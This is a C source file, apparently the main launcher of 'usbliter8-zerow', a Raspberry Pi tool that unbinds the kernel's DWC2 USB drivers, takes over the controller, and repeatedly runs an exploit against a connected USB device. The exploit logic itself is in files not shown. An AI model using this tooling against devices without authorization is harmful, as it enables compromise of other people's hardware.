#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <unistd.h>
#include <sched.h>
#include <sys/mman.h>

#include "platform.h"
#include "dwc2.h"
#include "bus.h"
#include "usb.h"
#include "led.h"
#include "exploit.h"
#include "log.h"

#define VERSION "1.0"

#define CONNECTION_FAIL_SLEEP_MS (500)

static dwc2_t g_dwc2;
static bus_t   g_bus;
static volatile int g_running = 1;

static void sighandler(int sig) {
    (void)sig;
    g_running = 0;
}

static void elevate_priority(void) {
    struct sched_param sp = { .sched_priority = sched_get_priority_max(SCHED_FIFO) };
    if (sched_setscheduler(0, SCHED_FIFO, &sp) != 0)
        INFO("warning: could not set RT priority (exploit timing may be less reliable)");

    if (mlockall(MCL_CURRENT | MCL_FUTURE) != 0)
        INFO("warning: mlockall failed");
}

static void usage(const char *argv0) {
    printf("usage: %s [-s] [-h]\n", argv0);
    printf("  -s   shell (interactive) mode\n");
    printf("  -h   this help\n");
}

static void help(void) {
    printf("'e'\texploit\n");
    printf("'r'\tbus reset\n");
    printf("'q'\tquit\n");
    printf("'h'\thelp\n");
}

static void do_shell(void) {
    char buf[4] = {0};

    printf("\nDEBUG build, starting command prompt\n\n");
    help();
    printf("\n");

    while (g_running) {
        printf("> ");
        fflush(stdout);

        if (!fgets(buf, sizeof(buf), stdin))
            break;

        char c = buf[0];

        switch (c) {
        case 'r':
            printf("resetting the bus...\n");
            usb_bus_reset_open_ep0();
            break;

        case 'e':
            usb_bus_reset_open_ep0();
            if (exploit_run() == -2)
                printf("failed to discover a device\n");
            break;

        case 'q':
            g_running = 0;
            break;

        case 'h':
            help();
            break;

        case '\n':
            break;

        default:
            printf("unknown command '%c'\n", c);
            break;
        }
    }
}

static void do_auto(void) {
    while (g_running) {
        int ret = exploit_run();

        if (ret == -2) {
            usleep(CONNECTION_FAIL_SLEEP_MS * 1000);
            usb_bus_reset_open_ep0();
            continue;
        }

        if (ret != 0) {
            INFO("\nfatal failure");
            break;
        }

        INFO("\nsuccess");
        break;
    }
}

int main(int argc, char **argv) {
    int shell_mode = 0;

    int opt;
    while ((opt = getopt(argc, argv, "sh")) != -1) {
        switch (opt) {
        case 's':
            shell_mode = 1;
            break;
        case 'h':
            usage(argv[0]);
            return 0;
        default:
            usage(argv[0]);
            return 1;
        }
    }

    if (geteuid() != 0) {
        fprintf(stderr, "error: must run as root (need /dev/mem access)\n");
        return 1;
    }

    signal(SIGINT, sighandler);
    signal(SIGTERM, sighandler);

    led_init();
    led_set_state(LED_STATE_BOOTING);

    enum pi_model model = platform_detect();
    if (model == PI_UNKNOWN) {
        INFO("error: unrecognized board (not a supported Raspberry Pi)");
        return 1;
    }

    if (model == PI_5) {
        INFO("error: Pi 5 uses xHCI (not DWC2) — not yet supported");
        return 1;
    }

    uint32_t base = platform_dwc2_base(model);
    if (!base) {
        INFO("error: no DWC2 base address for this platform");
        return 1;
    }

    INFO("\n============ usbliter8-zerow v%s ============", VERSION);
    INFO("running on %s", platform_name(model));

    if (platform_has_hub(model)) {
        INFO("WARNING: this board routes USB through an internal hub.");
        INFO("         reliability may be significantly reduced.");
        INFO("         Pi Zero W or Pi 4 USB-C is recommended.\n");
    }

    INFO("taking over DWC2 controller...");
    (void)system("echo '' > /sys/bus/platform/drivers/dwc_otg/unbind 2>/dev/null");
    (void)system("echo '' > /sys/bus/platform/drivers/dwc2/unbind 2>/dev/null");
    (void)system("modprobe -r dwc2 2>/dev/null");
    (void)system("modprobe -r dwc_otg 2>/dev/null");

    if (dwc2_init(&g_dwc2, base) != 0) {
        INFO("error: DWC2 init failed");
        return 1;
    }

    dwc2_port_power(&g_dwc2, true);

    bus_init(&g_bus, &g_dwc2);

    elevate_priority();

    usleep(2000 * 1000);

    led_set_state(LED_STATE_IDLE);

    INFO("built for %s, DWC2 @ 0x%08X\n", platform_name(model), base);

    usb_start(&g_bus);
    usb_bus_init();
    usb_bus_wait_for_device();
    usb_bus_reset_open_ep0();

    if (shell_mode)
        do_shell();
    else
        do_auto();

    usb_stop();
    dwc2_deinit(&g_dwc2);

    return 0;
}
